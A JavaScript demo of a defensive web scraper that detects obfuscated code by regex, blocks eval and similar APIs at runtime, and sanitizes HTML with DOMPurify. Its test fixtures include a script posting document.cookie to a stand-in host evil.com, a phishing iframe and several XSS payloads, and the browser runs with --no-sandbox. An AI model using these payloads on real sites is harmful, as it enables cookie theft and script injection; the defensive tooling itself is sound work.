import puppeteer from 'puppeteer';
import DOMPurify from 'isomorphic-dompurify';


class JavaScriptThreatDetector {
  constructor() {
    this.patterns = [
      {
        name: 'eval',
        regex: /\beval\s*\(/gi,
        severity: 'high',
        description: 'Direct eval() usage'
      },
      {
        name: 'function_constructor',
        regex: /new\s+Function\s*\(/gi,
        severity: 'high',
        description: 'Function constructor usage'
      },
      {
        name: 'base64_decode',
        regex: /atob\s*\(/gi,
        severity: 'medium',
        description: 'Base64 decoding (often used for obfuscation)'
      },
      {
        name: 'string_fromcharcode',
        regex: /String\s*\.\s*fromCharCode/gi,
        severity: 'medium',
        description: 'Character code conversion (obfuscation technique)'
      },
      {
        name: 'wasm',
        regex: /WebAssembly\s*\.\s*(compile|instantiate)/gi,
        severity: 'high',
        description: 'WebAssembly usage'
      },
      {
        name: 'settimeout_string',
        regex: /setTimeout\s*\(\s*['"`]/gi,
        severity: 'medium',
        description: 'setTimeout with string code'
      },
      {
        name: 'document_write',
        regex: /document\s*\.\s*write/gi,
        severity: 'low',
        description: 'document.write usage'
      },
      {
        name: 'innerhtml',
        regex: /\.innerHTML\s*=/gi,
        severity: 'low',
        description: 'innerHTML assignment'
      },
      {
        name: 'fetch_suspicious',
        regex: /fetch\s*\(\s*['"`]https?:\/\/(?!.*(?:your-domain|localhost))/gi,
        severity: 'medium',
        description: 'External fetch call'
      },
      {
        name: 'hex_obfuscation',
        regex: /_0x[a-f0-9]{4,}/gi,
        severity: 'high',
        description: 'Hex variable obfuscation pattern'
      }
    ];
  }
  
  scan(code) {
    const threats = [];
    let totalScore = 0;
    
    this.patterns.forEach(pattern => {
      const matches = code.match(pattern.regex);
      
      if (matches && matches.length > 0) {
        const score = this.getSeverityScore(pattern.severity) * matches.length;
        totalScore += score;
        
        threats.push({
          name: pattern.name,
          description: pattern.description,
          severity: pattern.severity,
          count: matches.length,
          score: score,
          samples: matches.slice(0, 3).map(m => m.substring(0, 50))
        });
      }
    });
    
    return {
      threats,
      totalScore,
      threatLevel: this.calculateThreatLevel(totalScore),
      safe: totalScore === 0
    };
  }
  
  getSeverityScore(severity) {
    const scores = {
      low: 1,
      medium: 5,
      high: 10
    };
    return scores[severity] || 1;
  }
  
  calculateThreatLevel(score) {
    if (score === 0) return 'safe';
    if (score < 10) return 'low';
    if (score < 30) return 'medium';
    if (score < 60) return 'high';
    return 'critical';
  }
}


class RuntimeBlocker {
  constructor(options = {}) {
    this.blockEval = options.blockEval !== false;
    this.blockFunction = options.blockFunction !== false;
    this.blockWasm = options.blockWasm !== false;
    this.blockStringTimers = options.blockStringTimers !== false;
    this.logAttempts = options.logAttempts !== false;
  }
  
  generateBlockingCode() {
    return `
(function() {
  'use strict';
  
  const blocked = [];
  
  ${this.blockEval ? `
  const originalEval = window.eval;
  window.eval = function() {
    ${this.logAttempts ? `
    console.error('[BLOCKED] eval() attempt:', new Error().stack);
    blocked.push({ api: 'eval', timestamp: Date.now() });
    ` : ''}
    throw new Error('eval() is blocked by security policy');
  };
  window.eval.toString = () => 'function eval() { [native code] }';
  ` : ''}
  
  ${this.blockFunction ? `
  const OriginalFunction = window.Function;
  window.Function = function() {
    ${this.logAttempts ? `
    console.error('[BLOCKED] Function() attempt:', new Error().stack);
    blocked.push({ api: 'Function', timestamp: Date.now() });
    ` : ''}
    throw new Error('Function constructor is blocked by security policy');
  };
  window.Function.toString = () => 'function Function() { [native code] }';
  ` : ''}
  
  ${this.blockWasm ? `
  if (window.WebAssembly) {
    const originalCompile = WebAssembly.compile;
    const originalInstantiate = WebAssembly.instantiate;
    
    WebAssembly.compile = function() {
      ${this.logAttempts ? `
      console.error('[BLOCKED] WebAssembly.compile() attempt');
      blocked.push({ api: 'wasm_compile', timestamp: Date.now() });
      ` : ''}
      throw new Error('WebAssembly is blocked by security policy');
    };
    
    WebAssembly.instantiate = function() {
      ${this.logAttempts ? `
      console.error('[BLOCKED] WebAssembly.instantiate() attempt');
      blocked.push({ api: 'wasm_instantiate', timestamp: Date.now() });
      ` : ''}
      throw new Error('WebAssembly is blocked by security policy');
    };
  }
  ` : ''}
  
  ${this.blockStringTimers ? `
  const originalSetTimeout = window.setTimeout;
  const originalSetInterval = window.setInterval;
  
  window.setTimeout = function(fn, delay) {
    if (typeof fn === 'string') {
      ${this.logAttempts ? `
      console.error('[BLOCKED] setTimeout with string code');
      blocked.push({ api: 'setTimeout_string', timestamp: Date.now() });
      ` : ''}
      throw new Error('setTimeout with string code is blocked');
    }
    return originalSetTimeout.apply(this, arguments);
  };
  
  window.setInterval = function(fn, delay) {
    if (typeof fn === 'string') {
      ${this.logAttempts ? `
      console.error('[BLOCKED] setInterval with string code');
      blocked.push({ api: 'setInterval_string', timestamp: Date.now() });
      ` : ''}
      throw new Error('setInterval with string code is blocked');
    }
    return originalSetInterval.apply(this, arguments);
  };
  ` : ''}
  
  window.__getBlockedAttempts = function() {
    return blocked;
  };
  
  ${this.logAttempts ? `
  console.log('[Security] Runtime protection active');
  console.log('[Security] Blocked APIs:', [
    ${this.blockEval ? "'eval'" : ''},
    ${this.blockFunction ? "'Function'" : ''},
    ${this.blockWasm ? "'WebAssembly'" : ''},
    ${this.blockStringTimers ? "'setTimeout/setInterval(string)'" : ''}
  ].filter(Boolean).join(', '));
  ` : ''}
})();
    `.trim();
  }
}


class SecureScraper {
  constructor(options = {}) {
    this.threatDetector = new JavaScriptThreatDetector();
    this.runtimeBlocker = new RuntimeBlocker({
      blockEval: true,
      blockFunction: true,
      blockWasm: true,
      blockStringTimers: true,
      logAttempts: true
    });
    
    this.htmlSanitizerConfig = {
      ALLOWED_TAGS: [
        'div', 'span', 'p', 'a', 'img', 'h1', 'h2', 'h3', 'h4', 'h5', 'h6',
        'ul', 'ol', 'li', 'table', 'thead', 'tbody', 'tr', 'td', 'th',
        'br', 'strong', 'em', 'u', 'i', 'b', 'blockquote', 'pre', 'code'
      ],
      ALLOWED_ATTR: [
        'href', 'src', 'alt', 'title', 'class', 'id', 'width', 'height'
      ],
      FORBID_TAGS: [
        'script', 'iframe', 'object', 'embed', 'link', 'style', 'base'
      ],
      FORBID_ATTR: [
        'onclick', 'onerror', 'onload', 'onmouseover', 'onfocus', 'onblur'
      ],
      ALLOW_DATA_ATTR: false,
      KEEP_CONTENT: true,
      RETURN_DOM: false,
      RETURN_DOM_FRAGMENT: false
    };
  }
  
  /**
   * Sanitize HTML content
   */
  sanitizeHTML(html) {
    const result = {
      original: html,
      sanitized: null,
      removed: []
    };
    
    // Use DOMPurify
    result.sanitized = DOMPurify.sanitize(html, this.htmlSanitizerConfig);
    
    // Track what was removed
    const removedScripts = (html.match(/<script[^>]*>[\s\S]*?<\/script>/gi) || []).length;
    const removedIframes = (html.match(/<iframe[^>]*>/gi) || []).length;
    const removedEvents = (html.match(/on\w+\s*=/gi) || []).length;
    
    if (removedScripts > 0) result.removed.push(`${removedScripts} script tags`);
    if (removedIframes > 0) result.removed.push(`${removedIframes} iframes`);
    if (removedEvents > 0) result.removed.push(`${removedEvents} event handlers`);
    
    return result;
  }
  
  /**
   * Extract and scan JavaScript from HTML
   */
  extractAndScanJS(html) {
    const scripts = [];
    
    // Extract inline scripts
    const scriptRegex = /<script[^>]*>([\s\S]*?)<\/script>/gi;
    let match;
    
    while ((match = scriptRegex.exec(html)) !== null) {
      scripts.push({
        type: 'inline',
        content: match[1]
      });
    }
    
    // Extract external script sources
    const srcRegex = /<script[^>]*src=["']([^"']+)["']/gi;
    while ((match = srcRegex.exec(html)) !== null) {
      scripts.push({
        type: 'external',
        src: match[1]
      });
    }
    
    // Scan all inline scripts for threats
    const allThreats = [];
    let totalScore = 0;
    
    scripts.forEach((script, idx) => {
      if (script.type === 'inline' && script.content) {
        const scan = this.threatDetector.scan(script.content);
        
        if (!scan.safe) {
          allThreats.push({
            scriptIndex: idx,
            ...scan
          });
          totalScore += scan.totalScore;
        }
      }
    });
    
    return {
      scripts,
      threats: allThreats,
      totalScore,
      threatLevel: this.threatDetector.calculateThreatLevel(totalScore),
      safe: allThreats.length === 0
    };
  }
  
  /**
   * Complete scraping workflow with security
   */
  async scrape(url, options = {}) {
    const browser = await puppeteer.launch({ 
      headless: 'new',
      args: ['--no-sandbox', '--disable-setuid-sandbox']
    });
    
    const page = await browser.newPage();
    const result = {
      url,
      success: false,
      rawHTML: null,
      sanitizedHTML: null,
      jsAnalysis: null,
      blockedAttempts: [],
      error: null
    };
    
    try {
      // STEP 1: Inject runtime blocker BEFORE navigation
      const blockingCode = this.runtimeBlocker.generateBlockingCode();
      await page.evaluateOnNewDocument(blockingCode);
      
      console.log(`[Scraper] Injected runtime protection`);
      
      // STEP 2: Navigate to page
      console.log(`[Scraper] Navigating to ${url}`);
      await page.goto(url, { 
        waitUntil: 'networkidle2',
        timeout: 30000
      });
      
      // STEP 3: Get raw HTML
      result.rawHTML = await page.content();
      console.log(`[Scraper] Downloaded ${result.rawHTML.length} bytes`);
      
      // STEP 4: Analyze JavaScript threats
      console.log(`[Scraper] Analyzing JavaScript...`);
      result.jsAnalysis = this.extractAndScanJS(result.rawHTML);
      
      console.log(`[Scraper] Found ${result.jsAnalysis.scripts.length} scripts`);
      console.log(`[Scraper] Threat level: ${result.jsAnalysis.threatLevel.toUpperCase()}`);
      
      // STEP 5: Check for blocked runtime attempts
      await new Promise(resolve => setTimeout(resolve, 2000)); // Wait for JS to execute
      
      try {
        result.blockedAttempts = await page.evaluate(() => {
          if (typeof window.__getBlockedAttempts === 'function') {
            return window.__getBlockedAttempts();
          }
          return [];
        });
        
        if (result.blockedAttempts.length > 0) {
          console.log(`[Scraper] BLOCKED ${result.blockedAttempts.length} runtime attacks!`);
        }
      } catch (e) {
        // No blocked attempts
      }
      
      // STEP 6: Sanitize HTML
      console.log(`[Scraper] Sanitizing HTML...`);
      const htmlResult = this.sanitizeHTML(result.rawHTML);
      result.sanitizedHTML = htmlResult.sanitized;
      
      if (htmlResult.removed.length > 0) {
        console.log(`[Scraper] Removed: ${htmlResult.removed.join(', ')}`);
      }
      
      result.success = true;
      
    } catch (error) {
      console.error(`[Scraper] Error: ${error.message}`);
      result.error = error.message;
    } finally {
      await browser.close();
    }
    
    return result;
  }
}

async function main() {
  console.log('╔════════════════════════════════════════════════════════════╗');
  console.log('║  Lightweight Sanitization Demo                            ║');
  console.log('║  DOMPurify + Runtime Blocking + Pattern Detection         ║');
  console.log('╚════════════════════════════════════════════════════════════╝\n');

  
  console.log('=== DEMO 1: JavaScript Threat Detection ===\n');
  
  const detector = new JavaScriptThreatDetector();
  
  const maliciousJS = `
// Normal code
const greeting = 'Hello, World!';
console.log(greeting);

// MALICIOUS: eval with obfuscation
eval(atob('Y29uc29sZS5sb2coImV2aWwiKQ=='));

// MALICIOUS: Function constructor
const evil = new Function('return document.cookie');

// MALICIOUS: setTimeout with string
setTimeout('alert("XSS")', 1000);

// MALICIOUS: String obfuscation
const _0x1234 = String.fromCharCode(97, 108, 101, 114, 116);

// MALICIOUS: WebAssembly
WebAssembly.compile(new Uint8Array([0, 97, 115, 109]));
  `;
  
  const scan = detector.scan(maliciousJS);
  
  console.log('JavaScript Code Scan Results:');
  console.log('─'.repeat(60));
  console.log(`Threat Level: ${scan.threatLevel.toUpperCase()}`);
  console.log(`Total Score: ${scan.totalScore}`);
  console.log(`Safe: ${scan.safe ? '✓' : '✗'}\n`);
  
  if (scan.threats.length > 0) {
    console.log('Threats Detected:');
    scan.threats.forEach(threat => {
      console.log(`\n  • ${threat.description}`);
      console.log(`    Severity: ${threat.severity.toUpperCase()}`);
      console.log(`    Count: ${threat.count}`);
      console.log(`    Score: ${threat.score}`);
      if (threat.samples.length > 0) {
        console.log(`    Sample: ${threat.samples[0]}...`);
      }
    });
  }
  
  console.log('\n');
  
  
  console.log('=== DEMO 2: HTML Sanitization (DOMPurify) ===\n');
  
  const maliciousHTML = `
<div class="content">
  <h1>Welcome</h1>
  <p>Safe paragraph text</p>
  
  <!-- MALICIOUS: Script injection -->
  <script>
    fetch('https://evil.com/steal', {
      method: 'POST',
      body: document.cookie
    });
  </script>
  
  <!-- MALICIOUS: Event handler -->
  <img src="x" onerror="alert('XSS')" />
  
  <!-- MALICIOUS: iframe -->
  <iframe src="https://evil.com/phishing"></iframe>
  
  <!-- MALICIOUS: javascript: protocol -->
  <a href="javascript:alert('XSS')">Click</a>
  
  <!-- Safe content -->
  <div class="footer">
    <p>Copyright 2024</p>
  </div>
</div>
  `;
  
  const scraper = new SecureScraper();
  const htmlResult = scraper.sanitizeHTML(maliciousHTML);
  
  console.log('Original HTML:');
  console.log(maliciousHTML.substring(0, 200) + '...\n');
  
  console.log('Sanitized HTML:');
  console.log(htmlResult.sanitized + '\n');
  
  console.log('Removed:');
  htmlResult.removed.forEach(item => {
    console.log(`  • ${item}`);
  });
  
  console.log('\n');
  
  
  console.log('=== DEMO 3: Runtime Blocking ===\n');
  
  const browser = await puppeteer.launch({ headless: 'new' });
  const page = await browser.newPage();
  
  const blocker = new RuntimeBlocker({ logAttempts: true });
  await page.evaluateOnNewDocument(blocker.generateBlockingCode());
  
  const messages = [];
  page.on('console', msg => messages.push(msg.text()));
  
  await page.setContent(`
<!DOCTYPE html>
<html>
<head><title>Test</title></head>
<body>
  <h1>Runtime Blocking Test</h1>
  <script>
    console.log('Testing blocked APIs...');
    
    // Try eval
    try {
      eval('console.log("evil")');
    } catch (e) {
      console.log('✓ eval blocked: ' + e.message);
    }
    
    // Try Function
    try {
      new Function('return 1')();
    } catch (e) {
      console.log('✓ Function blocked: ' + e.message);
    }
    
    // Try setTimeout with string
    try {
      setTimeout('console.log("bad")', 100);
    } catch (e) {
      console.log('✓ setTimeout(string) blocked: ' + e.message);
    }
    
    // This should work (function, not string)
    setTimeout(() => {
      console.log('✓ setTimeout(function) allowed');
    }, 50);
    
    console.log('Test complete!');
  </script>
</body>
</html>
  `);
  
  await new Promise(resolve => setTimeout(resolve, 500));
  
  console.log('Browser Console Output:');
  messages.forEach(msg => {
    console.log(`  ${msg}`);
  });
  
  await browser.close();
  
  console.log('\n');

  console.log('=== DEMO 4: Complete Secure Scraping ===\n');
  console.log('Creating malicious test page...\n');
  
  const testHTML = `
<!DOCTYPE html>
<html>
<head><title>Test Page</title></head>
<body>
  <h1>Product Page</h1>
  <p>Buy our amazing product!</p>
  
  <script>
    // Legitimate analytics
    console.log('Page loaded');
  </script>
  
  <script>
    // MALICIOUS: Injected skimmer
    eval(atob('Y29uc29sZS5sb2coInNraW1tZXIiKQ=='));
    
    // Try to steal form data
    setTimeout('document.querySelector("form").submit()', 5000);
  </script>
</body>
</html>
  `;
  
  const dataURL = 'data:text/html;base64,' + Buffer.from(testHTML).toString('base64');
  
  const finalScraper = new SecureScraper();
  const result = await finalScraper.scrape(dataURL);
  
  if (result.success) {
    console.log('✓ Scraping successful!\n');
    
    console.log('JavaScript Analysis:');
    console.log(`  Scripts found: ${result.jsAnalysis.scripts.length}`);
    console.log(`  Threat level: ${result.jsAnalysis.threatLevel.toUpperCase()}`);
    console.log(`  Total score: ${result.jsAnalysis.totalScore}\n`);
    
    if (result.jsAnalysis.threats.length > 0) {
      console.log('  Threats detected in JavaScript:');
      result.jsAnalysis.threats.forEach(threat => {
        console.log(`    • ${threat.threatLevel.toUpperCase()}: ${threat.threats.length} patterns`);
        threat.threats.forEach(t => {
          console.log(`      - ${t.description} (${t.count}x)`);
        });
      });
      console.log('');
    }
    
    if (result.blockedAttempts.length > 0) {
      console.log('  Runtime Attacks Blocked:');
      result.blockedAttempts.forEach(attempt => {
        console.log(`    • ${attempt.api} at ${new Date(attempt.timestamp).toISOString()}`);
      });
      console.log('');
    }
    
    console.log('Sanitized HTML preview:');
    console.log(result.sanitizedHTML.substring(0, 300) + '...\n');
  }
  
  console.log('═'.repeat(60));
  console.log('✓ All demos complete!');
  console.log('═'.repeat(60) + '\n');
}

main().catch(console.error);